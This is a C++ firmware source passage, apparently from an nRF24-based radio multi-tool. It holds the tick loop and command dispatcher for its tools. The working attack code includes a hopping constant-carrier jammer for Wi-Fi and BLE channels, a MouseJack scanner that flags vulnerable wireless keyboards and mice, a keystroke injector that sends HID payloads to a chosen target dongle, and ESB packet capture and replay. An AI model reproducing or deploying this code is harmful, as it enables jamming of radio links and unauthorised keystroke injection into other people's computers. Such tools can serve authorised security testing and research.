  if (!radioBegin(false)) {
    finishRpReplay(divcore::HW_FAULT, "no nrf24");
    return divcore::HW_FAULT;
  }
  s_rf->setAddressWidth(5);
  s_rf->setAutoAck(false);
  s_rf->stopListening();
  s_rf->setRetries(0, 0);
  s_rf->setDataRate(RF24_2MBPS);
  s_rf->setCRCLength(RF24_CRC_16);
  s_rf->setPayloadSize(kEsbPayload);
  s_rf->openWritingPipe(divnrf::kEsbPromiscAddr);
  s_rf->setChannel(s_rpCaps[index].channel);
  divrt::setTool(kEsbReplayTool, "replaying", 0, 0, 0);
  Serial.printf("[svc] nrf.esb_replay replay start index=%d ch=%u radio=%s\n", index,
                static_cast<unsigned>(s_rpCaps[index].channel), s_rfLabel);
  return divcore::OK;
}

// ── vtable ─────────────────────────────────────────────────────────────────
bool owns_(const char* tool) {
  return tool && (strncmp(tool, "nrf.", 4) == 0 || strcmp(tool, "ble.jammer") == 0);
}

void begin_() {}

void tick_(uint32_t now) {
  if (s_mode == M_SPECTRUM) {
    if (feature_active || !s_radioReady) {
      finishSpectrum(divcore::HW_FAULT, "radio lost");
      return;
    }
    if (s_stopReq) {
      finishSpectrum(divcore::OK, nullptr);
      return;
    }
    spectrumSample(now);
    return;
  }
  if (s_mode == M_ESB) {
    if (feature_active || !s_radioReady) {
      finishEsb(divcore::HW_FAULT, "radio lost");
      return;
    }
    if (s_stopReq) {
      finishEsb(divcore::OK, nullptr);
      return;
    }
    esbDrain(now);
    return;
  }
  if (s_mode == M_JAM) {
    if (feature_active || !s_radioReady) {
      finishJam(divcore::HW_FAULT, "radio lost");
      return;
    }
    if (s_stopReq) {
      finishJam(divcore::OK, "client stop");
      return;
    }
    if (now - s_jamStartMs >= kJamSessionMs) {
      finishJam(divcore::OK, "30s limit");
      return;
    }
    if (now - s_jamLastHopMs >= kJamHopMs) {
      s_jamLastHopMs = now;
      s_jamChannelIdx = (s_jamChannelIdx + 1) % s_jamChannelCount;
      s_jamChannel = s_jamChannels[s_jamChannelIdx];
      s_rf->setChannel(s_jamChannel);
      s_rf->startConstCarrier(RF24_PA_MAX, s_jamChannel);
    }
    divrt::setTool(s_jamTool, "running", 0, 0, now - s_jamStartMs);
    if (now - s_jamLastEventMs >= kJamEventMs) {
      s_jamLastEventMs = now;
      char line[120];
      char data[96];
      snprintf(line, sizeof line, "TX jammer mode=%s ch=%u", s_jamModeName,
               static_cast<unsigned>(s_jamChannel));
      snprintf(data, sizeof data, "{\"mode\":\"%s\",\"ch\":%u}",
               s_jamModeName, static_cast<unsigned>(s_jamChannel));
      divrt::emit("tx", s_jamTool, "start", s_cseq, 1, 0, line, data);
    }
    return;
  }
  if (s_mode == M_MJSCAN) {
    if (feature_active || !s_radioReady) {
      finishMjScan(divcore::HW_FAULT, "radio lost");
      return;
    }
    if (s_stopReq) {
      finishMjScan(divcore::OK, "client stop");
      return;
    }
    if (now - s_mjLastHopMs >= kMjHopMs) {
      s_mjLastHopMs = now;
      s_mjHopIdx = (s_mjHopIdx + 1) % static_cast<int>(sizeof divnrf::kMjChannels);
      s_mjChannel = divnrf::kMjChannels[s_mjHopIdx];
      s_rf->setChannel(s_mjChannel);
    }
    uint8_t payload[kEsbPayload];
    uint8_t guard = 0;
    bool gotEvent = false;
    while (s_rf->available() && guard < 6) {
      s_rf->read(payload, kEsbPayload);
      ++s_mjPackets;
      ++guard;
      char vendor[12] = "";
      bool vuln = false;
      uint8_t addr[5];
      if (!MouseJack::analyzeForService(payload, kEsbPayload, vendor, sizeof vendor,
                                        &vuln, addr)) {
        continue;
      }
      mjUpsert(addr, s_mjChannel, vendor, vuln);
      snprintf(s_mjEventLine, sizeof s_mjEventLine,
               "RX mj %s %02X:%02X:%02X:%02X:%02X ch=%u%s", vendor, addr[0], addr[1],
               addr[2], addr[3], addr[4], static_cast<unsigned>(s_mjChannel),
               vuln ? " VULN" : "");
      gotEvent = true;
    }
    if (gotEvent && now - s_mjLastEventMs >= kMjEventMs) {
      s_mjLastEventMs = now;
      char data[96];
      snprintf(data, sizeof data, "{\"packets\":%lu,\"devices\":%u,\"vuln\":%u}",
               static_cast<unsigned long>(s_mjPackets), static_cast<unsigned>(s_mjCount),
               static_cast<unsigned>(s_mjVuln));
      divrt::emit("rx", kMjScanTool, "scan", s_cseq, 1, divcore::OK, s_mjEventLine, data,
                  0);
    }
    divrt::setTool(kMjScanTool, "scanning", 0, 0, now - s_startMs);
    return;
  }
  if (s_mode == M_MJINJECT) {
    if (feature_active || !s_radioReady) {
      finishMjInject(divcore::HW_FAULT, "radio lost");
      return;
    }
    if (s_stopReq) {
      finishMjInject(divcore::OK, "client stop");
      return;
    }
    if (!s_injSentKeepalive) {
      if (now - s_injLastStepMs < 5) return;
      injWriteKeepalive();
      s_injSentKeepalive = true;
      s_injLastStepMs = now;
      return;
    }
    if (now - s_injLastStepMs < kMjInjectKeyMs) return;
    if (s_injKeyDown) {
      injWriteHid(0, 0);
      s_injKeyDown = false;
      s_injLastStepMs = now;
      if (++s_injTryIdx >= 3) {
        s_injTryIdx = 0;
        ++s_injCharIdx;
        ++s_injSent;
      }
      return;
    }
    uint8_t mod = 0;
    uint8_t key = 0;
    while (s_injCharIdx < s_injTextLen &&
           !MouseJackInject::charToHidForService(s_injText[s_injCharIdx], &mod, &key)) {
      ++s_injCharIdx;
      s_injTryIdx = 0;
    }
    if (s_injCharIdx >= s_injTextLen) {
      injWriteKeepalive();
      finishMjInject(divcore::OK, "done");
      return;
    }
    const MjTarget& t = s_mjTargets[s_injTarget];
    const int chs[3] = {t.channel, (t.channel + 1) % 84, (t.channel + 83) % 84};
    s_rf->setChannel(static_cast<uint8_t>(chs[s_injTryIdx]));
    injWriteHid(mod, key);
    s_injKeyDown = true;
    s_injLastStepMs = now;
    divrt::setTool(kMjInjectTool, "running", 0,
                   static_cast<uint16_t>((s_injSent * 100u) /
                                         (s_injTextLen ? s_injTextLen : 1)),
                   now - s_startMs);
    return;
  }
  if (s_mode == M_RP_CAPTURE) {
    if (feature_active || !s_radioReady) {
      finishRpCapture(divcore::HW_FAULT, "radio lost");
      return;
    }
    if (s_stopReq) {
      finishRpCapture(divcore::OK, "client stop");
      return;
    }
    if (now - s_rpLastHopMs >= kRpHopMs) {
      s_rpLastHopMs = now;
      s_rpHopIdx =
          (s_rpHopIdx + 1) % static_cast<int>(sizeof divnrf::kEsbReplayHopChannels);
      s_rpChannel = divnrf::kEsbReplayHopChannels[s_rpHopIdx];
      s_rf->setChannel(s_rpChannel);
    }
    uint8_t payload[kEsbPayload];
    uint8_t guard = 0;
    while (s_rf->available() && guard < 6) {
      s_rf->read(payload, kEsbPayload);
      ++s_rpHeard;
      ++guard;
      int len = kEsbPayload;
      while (len > 1 && payload[len - 1] == 0x00) --len;
      int zeros = 0;
      int ff = 0;
      for (int i = 0; i < len; ++i) {
        if (payload[i] == 0x00) ++zeros;
        if (payload[i] == 0xFF) ++ff;
      }
      if (len < 2 || zeros >= len - 1 || ff >= len - 1) continue;
      if (s_rpCount > 0 && s_rpCaps[0].channel == s_rpChannel &&
          s_rpCaps[0].len == len && memcmp(s_rpCaps[0].data, payload, len) == 0) {
        continue;
      }
      for (int i = kRpMaxCaptures - 1; i > 0; --i) s_rpCaps[i] = s_rpCaps[i - 1];
      s_rpCaps[0].channel = s_rpChannel;
      s_rpCaps[0].len = static_cast<uint8_t>(len);
      memset(s_rpCaps[0].data, 0, kEsbPayload);
      memcpy(s_rpCaps[0].data, payload, len);
      if (s_rpCount < kRpMaxCaptures) ++s_rpCount;
    }
    divrt::setTool(kEsbReplayTool, "capturing", 0, 0, now - s_startMs);
    return;
  }
  if (s_mode == M_RP_REPLAY) {
    if (feature_active || !s_radioReady) {
      finishRpReplay(divcore::HW_FAULT, "radio lost");
      return;
    }
    if (s_stopReq) {
      finishRpReplay(divcore::OK, "client stop");
      return;
    }
    if (s_rpBurstsLeft <= 0) {
      finishRpReplay(divcore::OK, "done");
      return;
    }
    if (now - s_rpReplayLastMs < 10) return;
    const RpCapture& cap = s_rpCaps[s_rpReplayIdx];
    uint8_t payload[kEsbPayload];
    memcpy(payload, cap.data, kEsbPayload);
    int ch = cap.channel;
    if (s_rpReplayStep == 1) ch = (ch + 1) % 84;
    s_rf->setChannel(static_cast<uint8_t>(ch));
    s_rf->write(payload, kEsbPayload);
    ++s_rpReplayStep;
    --s_rpBurstsLeft;
    s_rpReplayLastMs = now;
    if (s_rpBurstsLeft <= 0) finishRpReplay(divcore::OK, "done");
    return;
  }
}

uint16_t dispatch_(const divcore::CmdIn& cmd, char* why, size_t whyN,
                   const char** busyGroup) {
  if (strcmp(cmd.action, "stop") == 0) {
    // Idempotent for every nrf.* tool + ble.jammer: always OK, finished in tick_().
    if (s_mode != M_IDLE) s_stopReq = true;
    else {
      const char* o = divrt::owner();
      if (o && o[0] && (strncmp(o, "nrf.", 4) == 0 || strcmp(o, "ble.jammer") == 0))
        divrt::release(o);
      // Never stomp another tool's header: only clear the state we own.
      if (strcmp(divcore::state().tool.id, cmd.tool) == 0)
        divrt::setTool(cmd.tool, "idle");
    }
    return divcore::OK;
  }
  if (strcmp(cmd.tool, kScanTool) == 0) {
    if (strcmp(cmd.action, "start") == 0) return startSpectrum(cmd, busyGroup);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kEsbTool) == 0) {
    if (strcmp(cmd.action, "sniff") == 0) return startEsb(cmd, busyGroup);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kProtoKillTool) == 0 || strcmp(cmd.tool, kBleJammerTool) == 0) {
    if (strcmp(cmd.action, "start") != 0) {
      if (why && whyN) snprintf(why, whyN, "action");
      return divcore::UNSUPPORTED;
    }
    const bool isBleJam = strcmp(cmd.tool, kBleJammerTool) == 0;
    const char* mode = isBleJam ? "ble" : "wifi";
    const divcore::ParamVal* mp = findParam(cmd, "mode");
    if (mp) {
      if (!mp->is_str) {
        if (why && whyN) snprintf(why, whyN, "param:mode");
        return divcore::BAD_PARAM;
      }
      mode = mp->s;
    }
    const uint8_t* chans = nullptr;
    int n = 0;
    const bool ok = isBleJam ? bleJammerChannelsFor(mode, &chans, &n)
                             : protoKillChannelsFor(mode, &chans, &n);
    if (!ok) {
      if (why && whyN) snprintf(why, whyN, "param:mode");
      return divcore::BAD_PARAM;
    }
    return startJam(cmd, isBleJam ? kBleJammerOwner : kProtoKillOwner, mode, chans, n,
                    isBleJam, busyGroup);
  }
  if (strcmp(cmd.tool, kMjScanTool) == 0) {
    if (strcmp(cmd.action, "scan") == 0) return startMjScan(cmd, busyGroup);
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (strcmp(cmd.tool, kMjInjectTool) == 0) {
    if (strcmp(cmd.action, "inject") != 0) {
      if (why && whyN) snprintf(why, whyN, "action");
      return divcore::UNSUPPORTED;
    }
    int target = 0;
    const divcore::ParamVal* tp = findParam(cmd, "target");
    if (tp) {
      target = tp->is_num ? static_cast<int>(tp->num + 0.5)
                          : (tp->is_str ? atoi(tp->s) : -1);
    }
    if (target < 0 || target >= kMjMaxTargets || target >= s_mjCount) {
      if (why && whyN) snprintf(why, whyN, "param:target");
      return divcore::BAD_PARAM;
    }
    int payloadIdx = 0;
    const divcore::ParamVal* pp = findParam(cmd, "payload");
    if (pp) {
      if (pp->is_str) {
        payloadIdx = -1;
        for (int i = 0; i < divnrf::kInjPayloadCount; ++i)
          if (strcmp(pp->s, divnrf::kInjPayloads[i]) == 0) payloadIdx = i;
      } else if (pp->is_num) {
        payloadIdx = static_cast<int>(pp->num + 0.5);
      } else {
        payloadIdx = -1;
      }
    }
    if (payloadIdx < 0 || payloadIdx >= divnrf::kInjPayloadCount) {
      if (why && whyN) snprintf(why, whyN, "param:payload");
      return divcore::BAD_PARAM;
    }
    return startMjInject(cmd, target, payloadIdx, busyGroup);
  }
  if (strcmp(cmd.tool, kEsbReplayTool) == 0) {
    if (strcmp(cmd.action, "capture") == 0) return startEsbCapture(cmd, busyGroup);
    if (strcmp(cmd.action, "replay") == 0) {
      int index = 0;
      const divcore::ParamVal* ip = findParam(cmd, "index");
      if (ip) {
        index = ip->is_num ? static_cast<int>(ip->num + 0.5)
                           : (ip->is_str ? atoi(ip->s) : -1);
      }
      if (index < 0 || index >= kRpMaxCaptures || index >= s_rpCount) {
        if (why && whyN) snprintf(why, whyN, "param:index");
        return divcore::BAD_PARAM;
      }
      return startEsbReplay(cmd, index, busyGroup);
    }
    if (why && whyN) snprintf(why, whyN, "action");
    return divcore::UNSUPPORTED;
  }
  if (why && whyN) snprintf(why, whyN, "legacy");
  return divcore::UNSUPPORTED;
}

size_t status_(const char* tool, char* out, size_t n) {
  if (!out || n == 0) return 0;
  int len;
  if (tool && strcmp(tool, kEsbTool) == 0) {
    len = snprintf(out, n, "{\"state\":\"%s\",\"packets\":%lu,\"last\":\"%s\"}",
                   modeName(), static_cast<unsigned long>(s_packets), s_lastHex);
  } else if (tool && strcmp(tool, kScanTool) == 0) {
    len = snprintf(out, n, "{\"state\":\"%s\",\"ch\":%u,\"peak\":%lu}", modeName(),
                   static_cast<unsigned>(s_ch), static_cast<unsigned long>(s_peak));
  } else if (tool && (strcmp(tool, kProtoKillTool) == 0 ||
                      strcmp(tool, kBleJammerTool) == 0)) {
    const bool running = s_mode == M_JAM && s_jamTool && strcmp(s_jamTool, tool) == 0;
    len = snprintf(out, n,
                   "{\"state\":\"%s\",\"mode\":\"%s\",\"ch\":%u}",
                   running ? "running" : "idle", running ? s_jamModeName : "",
                   static_cast<unsigned>(running ? s_jamChannel : 0));
  } else if (tool && strcmp(tool, kMjScanTool) == 0) {
    len = snprintf(out, n,
                   "{\"state\":\"%s\",\"devices\":%u,\"vuln\":%u,\"packets\":%lu}",
                   s_mode == M_MJSCAN ? "scanning" : "idle",
                   static_cast<unsigned>(s_mjCount), static_cast<unsigned>(s_mjVuln),
                   static_cast<unsigned long>(s_mjPackets));
  } else if (tool && strcmp(tool, kMjInjectTool) == 0) {
    len = snprintf(out, n, "{\"state\":\"%s\",\"sent\":%lu,\"target\":%d}",
                   s_mode == M_MJINJECT ? "running" : "idle",
                   static_cast<unsigned long>(s_injSent), s_injTarget);
  } else if (tool && strcmp(tool, kEsbReplayTool) == 0) {
    const char* st = s_mode == M_RP_CAPTURE ? "capturing"
                     : s_mode == M_RP_REPLAY ? "replaying"
                                             : "idle";
    len = snprintf(out, n, "{\"state\":\"%s\",\"count\":%u}", st,
                   static_cast<unsigned>(s_rpCount));
  } else {
    len = snprintf(out, n, "{\"state\":\"idle\"}");   // other nrf.* stay LEGACY
  }
  return len < 0 ? 0 : static_cast<size_t>(len);
}

}  // namespace

const Service kNrfService = {"nrf", owns_, begin_, tick_, dispatch_, status_};

const NrfInfo& nrfInfo() { return g_info; }

}  // namespace divsvc
